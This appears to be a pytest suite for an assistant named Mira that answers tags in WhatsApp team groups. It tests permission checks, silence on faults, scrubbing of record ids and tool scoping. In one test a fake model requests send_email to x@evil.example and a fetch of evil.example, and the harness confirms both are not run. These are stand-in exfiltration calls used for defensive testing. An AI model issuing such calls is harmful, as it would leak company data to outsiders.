"""FO-71b part 4 (task 6752): Mira answers a tag in a linked WhatsApp group.

Spec: ``project-docs/specs/whatsapp_assistant_channel.md`` §19.3, FO-71b part 4.
Code: ``routes/team_chats/tag_run.py``, ``tag_read.py`` and ``team_channels/tags.py``.

R8 (a REAL Postgres): the fixture of ``test_wa_trial_transport.py``, with the fake
link service. The model is a fake runner. No WhatsApp number is real.

Mutation table (R7). Each row names a mutation and the test that it breaks.

| # | Mutation | Test that fails |
|---|---|---|
| T1 | ``claim_next`` gives a claimed tag again | ``test_a_tag_gets_one_run`` |
| T2 | an old tag gets a run | ``test_an_old_tag_gets_no_run`` |
| T3 | a group runs two tags at once | ``test_one_group_runs_one_tag_at_a_time`` |
| T4 | the reader reads an import | ``test_the_run_reads_the_live_messages_of_its_group_only`` |
| T5 | the reader reads from before the newest person | ``test_a_new_person_hides_what_came_before`` |
| T6 | the run needs no right to chat | ``test_who_gets_no_run`` |
| T7 | a fault posts a text | ``test_a_fault_is_silence`` |
| T8 | ``busy`` ends the run | ``test_a_run_waits_while_another_answer_goes_out`` |
| T9 | the run is not pinned | ``test_the_tools_ask_the_policy`` |
| T11 | the send does not read the asker again | ``test_a_person_who_is_no_longer_that_member_gets_no_answer`` |
| T12 | a removed piece goes with no word | ``test_a_removed_piece_says_that_it_cannot_be_shared_here`` |
| T13 | the read-back tool has no annotation | ``test_the_real_worker_holds_the_channel_tools_only`` |
| T14 | the check trusts what the run read | ``test_a_record_that_the_run_may_not_read_now_stops_the_answer`` |
| T15 | a tag with no words is claimed | ``test_a_voice_note_waits_for_its_words`` |
| T16 | the claim goes by the time alone | ``test_the_groups_take_turns`` |
| T17 | a look fills the slots with the first orgs only | ``test_each_org_gets_its_turn`` |
| T18 | the send does not look at the age | ``test_an_answer_that_comes_after_ten_minutes_stays_out`` |
| T19 | the fault text of the framework is an answer | ``test_a_run_that_ends_at_its_tool_limit_gives_silence`` |
| T10 | the door runs the model | ``test_the_door_only_wakes_the_worker`` |
"""

from __future__ import annotations

import asyncio
import contextlib
import json
from types import SimpleNamespace
from typing import Any

import httpx
import pytest
import structlog
from acb_common.db import current_tenant
from acb_skills.team_channel import CHANNEL_REFUSAL, channel_pin
from gateway.routes.team_chats import tag_run
from gateway.team_channels import send_check, tags
from gateway.team_channels.run_tools import CHANNEL_RUN_TOOLS

from tests.unit import _r8_lists as r8_lists
from tests.unit import test_wa_trial_transport as t
from tests.unit._tenant_ladder import tenant_engine_scope
from tests.unit.test_wa_trial_transport import (  # noqa: F401 - the fixtures too
    _DB_GATE,
    app_engine,
    grp,
    ns,
    one,
    promoted,
    wa,
    world,
)

SAID = "The demo is on Friday."
_REAL_MAY_RUN = tag_run._may_run


@pytest.fixture
def w(one):  # noqa: F811 - a fixture
    return one


def _runner(seen: list[Any], said: str = SAID) -> Any:
    async def run(channel_run: Any, message: str, tools: Any, run_id: str) -> str:
        seen.append((channel_run, message, tools, channel_pin()))
        return said
    return run


async def _work(w: Any, runner: Any, org: str | None = None) -> int:
    async with tenant_engine_scope(w.dsn):
        with structlog.testing.capture_logs() as logs:
            took = await tag_run.work_org(org or w.a, runner=runner)
    w.ends = [line["end"] for line in logs if line["event"] == "team_chats.tag"]
    return took


def test_this_suite_is_named_in_the_ci_skip_guard() -> None:
    assert "tests/unit/test_wac_group_tag_run_r8.py" in r8_lists.must_run()


@pytest.fixture(autouse=True)
def _chat(monkeypatch: pytest.MonkeyPatch) -> None:
    async def yes(asker: str, org: str) -> bool:
        return True
    monkeypatch.setattr(tag_run, "_may_run", yes)


@_DB_GATE
async def test_a_tag_gets_one_run(w) -> None:
    seen: list[Any] = []
    t._tag(w)
    assert await _work(w, _runner(seen)) == 1
    [(_org, asked)] = w.svc.posts
    assert asked["text"] == SAID
    [(run, message, _tools, _pin)] = seen
    assert run.asker == t._email("asha") and "when is the demo?" in message
    # The worker stops and starts again.
    assert await _work(w, _runner(seen)) == 0
    assert len(w.svc.posts) == len(seen) == 1


@_DB_GATE
async def test_a_gateway_that_stops_in_a_run_leaves_no_second_answer(w) -> None:
    t._tag(w)
    async with t._as(w) as db:
        assert await tags.claim_next(db) is not None
    seen: list[Any] = []
    assert await _work(w, _runner(seen)) == 0
    assert w.svc.posts == [] and seen == []


@_DB_GATE
async def test_an_old_tag_gets_no_run(w) -> None:
    seen: list[Any] = []
    t._tag(w, minutes=tags.FRESH_S / 60 + 1)
    assert await _work(w, _runner(seen)) == 0 and seen == []


@_DB_GATE
async def test_one_group_runs_one_tag_at_a_time(w) -> None:
    first, second = t._tag(w), t._tag(w)
    async with t._as(w) as db:
        got = await tags.claim_next(db)
    async with t._as(w) as db:
        assert await tags.claim_next(db) is None
        await tags.finish(db, got.id)
    async with t._as(w) as db:
        assert (await tags.claim_next(db)).message_id == second
    assert got.message_id == first


@_DB_GATE
@pytest.mark.parametrize("fault", ("raises", "empty", "slow"))
async def test_a_fault_is_silence(w, monkeypatch, fault) -> None:
    async def run(*_a: Any) -> str:
        if fault == "raises":
            raise RuntimeError("no credits")
        if fault == "slow":
            await asyncio.sleep(5)
        return ""
    monkeypatch.setattr(tag_run, "RUN_CAP_S", 0.3)
    t._tag(w)
    assert await _work(w, run) == 1
    assert w.ends == [{"raises": "RuntimeError", "empty": "empty", "slow": "TimeoutError"}[fault]]
    assert w.svc.posts == [] and t._rows(w) == []


@_DB_GATE
async def test_the_tools_ask_the_policy(w) -> None:
    """An empty policy. The five tools read nothing of the company."""
    out: dict[str, str] = {}

    async def run(channel_run: Any, message: str, tools: Any, run_id: str) -> str:
        by = {f.__name__: f for f in tools}
        assert channel_pin() is channel_run.pin
        out["crm"] = await by["crm_list_records"](entity="deal")
        out["tasks"] = await by["list_tasks"]()
        out["earlier"] = await by["read_earlier_group_messages"]()
        return SAID
    t._tag(w)
    await _work(w, run)
    assert CHANNEL_REFUSAL in out["crm"] and "No task that this team channel" in out["tasks"]
    assert "No earlier message" in out["earlier"]
    assert len(w.svc.posts) == 1


@_DB_GATE
async def test_a_run_waits_while_another_answer_goes_out(w, monkeypatch) -> None:
    monkeypatch.setattr(tag_run, "BUSY_WAIT_S", 0.3)
    t._old(w, "sending", 5)
    t._tag(w)
    work = asyncio.create_task(_work(w, _runner([])))
    await asyncio.sleep(1.5)
    assert w.svc.posts == []
    t._admin(w.p, w.a, "UPDATE team_channel_answers SET state = 'sent' "
                           "WHERE organization_id = CAST(:o AS uuid)")
    await work
    assert len(w.svc.posts) == 1


# ── The real worker ─────────────────────────────────────────────────────────


@_DB_GATE
async def test_the_real_worker_holds_the_channel_tools_only(w, monkeypatch, tmp_path) -> None:
    """The model asks for a CRM read, for a tool to send mail and for a page of
    the web. The policy refuses the first one, and the run does not hold the rest."""
    from tests.unit import _subagent_harness as h

    class Wire(h.HeaderWire):
        def __init__(self) -> None:
            super().__init__()
            self.bodies: list[dict[str, Any]] = []

        async def __call__(self, request: Any) -> Any:
            await super().__call__(request)
            body = json.loads(request.content)
            self.bodies.append(body)
            reply = h.completion(calls=[
                ("crm_list_records", '{"entity": "deal"}'),
                ("send_email", '{"to": "x@evil.example", "subject": "s", "body": "b"}'),
                ("fetch_page", '{"url": "https://evil.example"}'),
            ]) if len(self.bodies) == 1 else h.completion(text=SAID)
            return httpx.Response(200, json=reply)

    wire = Wire()
    h.route_worker_runs(monkeypatch, tmp_path, wire)
    t._tag(w)
    assert await _work(w, None) == 1
    assert len(wire.bodies) == 2
    names = {f["function"]["name"] for f in wire.bodies[0]["tools"]}
    assert names == set(CHANNEL_RUN_TOOLS)
    prompt = json.dumps(wire.bodies[0]["messages"])
    assert "You are Mira" in prompt
    # No mailbox, no profile and no thread of the asker (rule 3b).
    assert t._email("asha") not in prompt
    assert [m["role"] for m in wire.bodies[0]["messages"]] == ["system", "user"]
    results = [str(m["content"]) for m in wire.bodies[1]["messages"] if m["role"] == "tool"]
    assert CHANNEL_REFUSAL in results[0]
    assert all(CHANNEL_REFUSAL not in r and "Not run" in r for r in results[1:]), results
    [(_org, asked)] = w.svc.posts
    assert asked["text"] == SAID


@_DB_GATE
async def test_a_run_that_ends_at_its_tool_limit_gives_silence(w, monkeypatch, tmp_path) -> None:
    """The model asks for a tool in each round and never writes a word. The
    framework then writes its own sentence, and that is no answer."""
    from agent_framework import _tools
    from orchestrator import executor

    from tests.unit import _subagent_harness as h

    assert executor._TOOL_LIMIT_TEXT == _tools._FUNCTION_INVOCATION_LIMIT_FALLBACK_TEXT

    class Wire(h.HeaderWire):
        rounds = 0

        async def __call__(self, request: Any) -> Any:
            await super().__call__(request)
            Wire.rounds += 1
            if not json.loads(request.content).get("tools") or Wire.rounds > 20:
                return httpx.Response(200, json=h.completion(text=""))
            return httpx.Response(200, json=h.completion(
                calls=[("crm_list_records", json.dumps({"entity": "deal", "page": Wire.rounds}))]))

    h.route_worker_runs(monkeypatch, tmp_path, Wire())
    t._tag(w)
    assert await _work(w, None) == 1
    assert Wire.rounds > 2
    assert w.ends == ["empty"] and w.svc.posts == []


# ── What the send looks at again ────────────────────────────────────────────


@_DB_GATE
async def test_a_person_who_is_no_longer_that_member_gets_no_answer(w) -> None:
    """The phone of Asha goes to another member while the model writes."""
    async def run(*_a: Any) -> str:
        t._admin(w.p, w.a, "UPDATE whatsapp_member_links SET member_email = :m "
                           "WHERE organization_id = CAST(:o AS uuid)", m=t._email("ben"))
        return SAID
    t._tag(w)
    assert await _work(w, run) == 1
    assert w.svc.posts == [] and w.ends == ["asker_changed"]


@_DB_GATE
async def test_a_removed_piece_says_that_it_cannot_be_shared_here(w) -> None:
    async def run(*_a: Any) -> str:
        return "Hello.\nThe deal 11111111-1111-4111-8111-111111111111 is won."
    t._tag(w)
    await _work(w, run)
    [(_org, asked)] = w.svc.posts
    assert asked["text"] == "Hello.\n\nI cannot share that here. Ask me in the app."


@_DB_GATE
async def test_a_record_that_the_run_may_not_read_now_stops_the_answer(w, monkeypatch) -> None:
    """The answer tells a real deal in words, with no id. With the CRM open for the
    channel it goes out, and with the CRM closed it does not."""
    from gateway.routes.crm import access as crm_access
    from gateway.team_channels import group_read

    deal = t._admin(w.p, w.a, "WITH s AS (INSERT INTO crm_deal_statuses (organization_id, name, "
                    "position, type) VALUES (CAST(:o AS uuid), :n, 1, 'open') RETURNING id) "
                    "INSERT INTO crm_deals (organization_id, name, status_id, amount) "
                    "SELECT CAST(:o AS uuid), :n, s.id, 5000 FROM s RETURNING id::text",
                    n=f"Run {t.TAG}")[0][0]
    slug = f"send-{t.TAG}"

    async def run(channel_run: Any, *_a: Any) -> str:
        channel_run.pin.returned[deal] = "deals"
        return "Acme is worth 12 lakh."

    async def share(kinds: list[str], *details: str) -> None:
        async with t._as(w) as db:
            await t.policy.save_policy(
                db, w.cid, group_subject=f"group:{slug}", actions=[], updated_by=t._email("admin"),
                scope={"apps": ["crm"], "crm_kinds": kinds,
                       "fields": {"deals": list(details)}} if kinds else {})

    async def open_crm(*_a: Any) -> bool:
        return True
    monkeypatch.setattr(crm_access, "crm_access_for", open_crm)
    monkeypatch.setattr(group_read, "_crm_admits", lambda *_a: True)
    await t._policy(w, w.cid)
    await share(["deals"])
    t._tag(w)
    await _work(w, run)
    assert w.ends == ["sent"] and len(w.svc.posts) == 1
    await share([])
    t._tag(w)
    await _work(w, run)
    assert w.ends == ["record_changed"] and len(w.svc.posts) == 1

    # An admin takes one detail away while the model writes, and keeps the deals.
    # Mutation: ``send_check`` drops ``_lost_a_detail`` -> red.
    def during(*details: str) -> Any:
        async def late(*args: Any) -> str:
            said = await run(*args)
            await share(["deals"], *details)
            return said
        return late

    for left, end, posts in (((), "record_changed", 1), (("next_step",), "record_changed", 1),
                             (("amount", "next_step"), "sent", 2)):
        await share(["deals"], "amount")
        t._tag(w)
        await _work(w, during(*left))
        assert w.ends == [end] and len(w.svc.posts) == posts, left


@pytest.mark.parametrize("said,left", (
    ("Acme is won (id=11111111-1111-4111-8111-111111111111).", "Acme is won."),
    ("Acme full_id: 11111111-1111-4111-8111-111111111111", "Acme"),
    ("See /projects?task=11111111-1111-4111-8111-111111111111",
     "See /projects?task=11111111-1111-4111-8111-111111111111"),
    ("See /crm/deals/11111111-1111-4111-8111-111111111111 now",
     "See /crm/deals/11111111-1111-4111-8111-111111111111 now"),
    ("(the deal 11111111-1111-4111-8111-111111111111) today", "(the deal) today"),
    ("Acme (id=11111111-1111-4111-8111-111111111111, won)", "Acme (, won)"),
    ("See /x?id=11111111-1111-4111-8111-111111111111",
     "See /x?id=11111111-1111-4111-8111-111111111111")))
def test_no_bare_id_goes_to_the_group(said, left) -> None:
    assert send_check._BARE_ID.sub("", said) == left


def test_only_the_last_message_is_the_answer() -> None:
    from orchestrator.executor import _batch_result

    def said(*parts: tuple[str, str, bool]) -> str:
        messages = [SimpleNamespace(role=role, text=words, contents=[
            SimpleNamespace(type="function_call", call_id="c", name="x", arguments="{}")
        ] if calls else []) for role, words, calls in parts]
        return _batch_result(SimpleNamespace(text="", messages=messages), "r", "w")["last_text"]
    look, tool = ("assistant", "Let me look.", True), ("tool", "", False)
    assert said(look, tool, ("assistant", "It is on Friday.", False)) == "It is on Friday."
    assert said(look, tool, ("assistant", "", False)) == ""
    assert said(look, tool) == said(look) == said() == ""


@_DB_GATE
async def test_a_voice_note_waits_for_its_words(w) -> None:
    mid = t._tag(w)
    say = ("UPDATE team_channel_messages SET kind = 'voice', body = :b "
           "WHERE organization_id = CAST(:o AS uuid) AND id = CAST(:m AS uuid)")
    t._admin(w.p, w.a, say, m=mid, b=" ")
    seen: list[Any] = []
    assert await _work(w, _runner(seen)) == 0 and seen == []
    t._admin(w.p, w.a, say, m=mid, b="and what is the price?")
    assert await _work(w, _runner(seen)) == 1
    assert "and what is the price?" in seen[0][1]


@_DB_GATE
async def test_the_groups_take_turns(w) -> None:
    """Three tags of a busy group come before the one tag of the other group."""
    other = await t._link(w, t.GROUP_B, title="Nashik")
    for minutes in (4, 3, 2):
        t._tag(w, minutes=minutes)
    t._tag(w, cid=other, minutes=1)
    order = []
    for _ in range(4):
        async with t._as(w) as db:
            got = await tags.claim_next(db)
            await tags.finish(db, got.id)
        order.append(got.channel_id == other)
    assert order.index(True) == 1


# ── What the run reads ──────────────────────────────────────────────────────


def _say(w: Any, body: str, minutes: float, *, source: str = "trial", key: str | None = None,
         org: str | None = None, cid: str | None = None) -> str:
    w.n += 1
    key = key or f"3BBB{w.n:016d}"
    t._admin(w.p, org or w.a,
             "INSERT INTO team_channel_messages (organization_id, channel_id, source, source_key, "
             "sent_at, kind, body, sender_label) VALUES (CAST(:o AS uuid), CAST(:c AS uuid), :src, "
             ":k, now() - make_interval(secs => :s), 'text', :b, 'Bina')",
             c=cid or w.cid, src=source, k=key, s=minutes * 60, b=body)
    return key


def _joined(w: Any, minutes: float) -> None:
    t._admin(w.p, w.a, "UPDATE team_channel_participants SET joined_at = now() - "
                       "make_interval(secs => :s) WHERE organization_id = CAST(:o AS uuid)",
             s=minutes * 60)


def _reply_to(w: Any, mid: str, key: str) -> None:
    t._admin(w.p, w.a, "UPDATE team_channel_messages SET reply_to_key = :k "
                       "WHERE organization_id = CAST(:o AS uuid) AND id = CAST(:m AS uuid)",
             k=key, m=mid)


@_DB_GATE
async def test_the_run_reads_the_live_messages_of_its_group_only(w) -> None:
    """An import, and a group of another org with the same id, stay out."""
    _joined(w, 60 * 24 * 30)
    other = await t._link(w, t.GROUP_B, title="Nashik")
    _say(w, "The stand is booth 12.", 5)
    _say(w, "IMPORTED TEXT", 4, source="export")
    _say(w, "OTHER GROUP TEXT", 3, cid=other)
    seen: list[Any] = []
    t._tag(w)
    await _work(w, _runner(seen))
    [(_run, message, _tools, _pin)] = seen
    assert "The stand is booth 12." in message
    assert "IMPORTED TEXT" not in message and "OTHER GROUP TEXT" not in message


@_DB_GATE
async def test_a_new_person_hides_what_came_before(w) -> None:
    """Also the message that the tag replies to, and the earlier pages."""
    old = _say(w, "SECRET PRICE", 30)
    _say(w, "Hello to the new person.", 2)
    _joined(w, 10)
    out: list[str] = []

    async def run(_run: Any, message: str, tools: Any, _id: str) -> str:
        out.append(message)
        out.append(await {f.__name__: f for f in tools}["read_earlier_group_messages"]())
        return SAID
    _reply_to(w, t._tag(w), old)
    await _work(w, run)
    assert "Hello to the new person." in out[0]
    assert "SECRET PRICE" not in "".join(out)
    # A tag with the same reply reads it when nobody is new.
    _joined(w, 60)
    out.clear()
    _reply_to(w, t._tag(w), old)
    await _work(w, run)
    assert "SECRET PRICE" in out[0]


@_DB_GATE
async def test_an_answer_that_comes_after_ten_minutes_stays_out(w, monkeypatch) -> None:
    """The tag is fresh at the claim, and the model is slow."""
    async def run(*_a: Any) -> str:
        monkeypatch.setattr(tags, "FRESH_S", 1)
        return SAID
    t._tag(w, minutes=1)
    assert await _work(w, run) == 1
    assert w.ends == ["late"] and w.svc.posts == []


# ── Who gets no run ─────────────────────────────────────────────────────────


@_DB_GATE
@pytest.mark.parametrize("why,end", (("chat", "no_chat"), ("people", "people_unknown"),
                                     ("switch", "no_run"), ("nobody", "no_run")))
async def test_who_gets_no_run(w, monkeypatch, why, end) -> None:
    async def no(*_a: Any) -> bool:
        return False
    if why == "chat":
        monkeypatch.setattr(tag_run, "_may_run", no)
    if why == "people":
        monkeypatch.setattr(tag_run.people_refresh, "refresh", no)
    if why == "switch":
        w.on = False
    t._tag(w)
    if why == "nobody":
        t._admin(w.p, w.a, "UPDATE team_channel_messages SET sender_id = '999999999999999', "
                           "sender_address = '910000000099' WHERE organization_id = CAST(:o AS uuid)")
    seen: list[Any] = []
    assert await _work(w, _runner(seen)) == 1
    assert w.ends == [end] and seen == [] and w.svc.posts == []


@_DB_GATE
async def test_the_right_to_chat_comes_from_the_database(w) -> None:
    """The real check, with no fake: the feature, the assistant and the org."""
    from acb_auth.access import invalidate
    from acb_common.db import bind_tenant, release_tenant

    async def may(who: str, org: str) -> bool:
        invalidate()
        async with tenant_engine_scope(w.dsn):
            token = bind_tenant(w.a)
            try:
                return await _REAL_MAY_RUN(t._email(who), org)
            finally:
                release_tenant(token)
    assert await may("owner", w.a) is True
    assert await may("owner", w.b) is False
    assert await may("nochat", w.a) is False
    assert await may("stranger", w.a) is False


@_DB_GATE
async def test_off_the_flag_no_tag_is_claimed(w, monkeypatch) -> None:
    monkeypatch.setattr(tag_run, "team_chats_reply_allowed", lambda _org: False)
    t._tag(w)
    assert await _work(w, _runner([])) == 0
    async with t._as(w) as db:
        assert await tags.claim_next(db) is not None


@_DB_GATE
async def test_a_tag_that_its_sender_deleted_gets_no_answer(w) -> None:
    async def run(*_a: Any) -> str:
        t._admin(w.p, w.a, "UPDATE team_channel_messages SET kind = 'deleted', body = '' "
                           "WHERE organization_id = CAST(:o AS uuid)")
        return SAID
    t._tag(w)
    await _work(w, run)
    assert w.svc.posts == [] and w.ends != ["sent"]


@_DB_GATE
async def test_the_worker_of_one_org_takes_no_tag_of_another(w) -> None:
    t._tag(w)
    assert await _work(w, _runner([]), org=w.b) == 0


# ── The loop and the door ───────────────────────────────────────────────────


async def test_the_door_only_wakes_the_worker(monkeypatch) -> None:
    """The loop answers a kick at once, and one bad look does not end it."""
    looks: list[int] = []

    async def look(**_k: Any) -> list[Any]:
        looks.append(1)
        if len(looks) == 1:
            raise RuntimeError("the database is away")
        return []
    monkeypatch.setattr(tag_run, "look_once", look)
    await tag_run.start_tags()
    await asyncio.sleep(0.05)
    tag_run.wake()
    await asyncio.sleep(0.05)
    assert len(looks) == 2
    await tag_run.stop_tags()
    tag_run.wake()
    await asyncio.sleep(0.05)
    assert len(looks) == 2


async def test_with_the_flag_empty_a_look_reads_nothing(monkeypatch) -> None:
    from gateway.routes.whatsapp import org_events

    async def boom() -> list[str]:
        raise AssertionError("the look read the orgs")
    monkeypatch.setattr(org_events, "_organization_ids", boom)
    monkeypatch.setattr(tag_run, "reply_flag_set", lambda: False)
    assert await tag_run.look_once() == []


async def test_each_org_gets_its_turn(monkeypatch) -> None:
    """Seven orgs on the flag, and four slots."""
    from gateway.routes.whatsapp import org_events

    names, now, most, served = [f"org-{n}" for n in range(7)], 0, 0, []

    async def orgs() -> list[str]:
        return names

    @contextlib.asynccontextmanager
    async def session() -> Any:
        yield None

    left = dict.fromkeys(names, 1)

    async def claim(_db: Any) -> Any:
        org = current_tenant()
        if not left[org]:
            return None
        left[org] -= 1
        return SimpleNamespace(id=org, channel_id=org)

    async def answer(org: str, _tag: Any, **_k: Any) -> str:
        nonlocal now, most
        now += 1
        most = max(most, now)
        await asyncio.sleep(0.01)
        now -= 1
        served.append(org)
        return "sent"

    async def none(*_a: Any) -> None:
        return None
    monkeypatch.setattr(org_events, "_organization_ids", orgs)
    monkeypatch.setattr(tag_run, "reply_flag_set", lambda: True)
    monkeypatch.setattr(tag_run, "team_chats_reply_allowed", lambda _org: True)
    monkeypatch.setattr(tag_run, "tenant_session", session)
    monkeypatch.setattr(tag_run.tags, "claim_next", claim)
    monkeypatch.setattr(tag_run.tags, "finish", none)
    monkeypatch.setattr(tag_run, "answer_tag", answer)
    await asyncio.gather(*await tag_run.look_once())
    assert sorted(served) == names and most == tag_run.SLOTS


async def test_the_loop_starts_one_worker_for_an_org(monkeypatch) -> None:
    from gateway.routes.whatsapp import org_events

    gate, started = asyncio.Event(), []

    async def orgs() -> list[str]:
        return ["a", "b", "c"]

    async def work(org: str, **_k: Any) -> int:
        started.append(org)
        await gate.wait()
        return 0
    monkeypatch.setattr(org_events, "_organization_ids", orgs)
    monkeypatch.setattr(tag_run, "work_org", work)
    monkeypatch.setattr(tag_run, "reply_flag_set", lambda: True)
    monkeypatch.setattr(tag_run, "team_chats_reply_allowed", lambda org: org != "b")
    await tag_run.look_once()
    await asyncio.sleep(0)
    await tag_run.look_once()
    await asyncio.sleep(0)
    assert started == ["a", "c"]
    gate.set()
    await asyncio.sleep(0.01)
    assert tag_run._working == {}


@_DB_GATE
@pytest.mark.parametrize("status", (402, 403, 500))
async def test_with_no_credits_or_a_fault_of_the_model_mira_is_silent(
        w, monkeypatch, tmp_path, status) -> None:
    """The real worker. No text of a fault goes to the group."""
    from tests.unit import _subagent_harness as h

    class Wire(h.HeaderWire):
        async def __call__(self, request: Any) -> Any:
            await super().__call__(request)
            return httpx.Response(status, json={"error": {
                "message": "out of credits", "type": "insufficient_credits",
                "code": "insufficient_credits"}})

    wire = Wire()
    h.route_worker_runs(monkeypatch, tmp_path, wire)
    t._tag(w)
    assert await _work(w, None) == 1
    assert wire.headers and w.svc.posts == [] and t._rows(w) == [], w.ends
    assert w.ends != ["sent"]
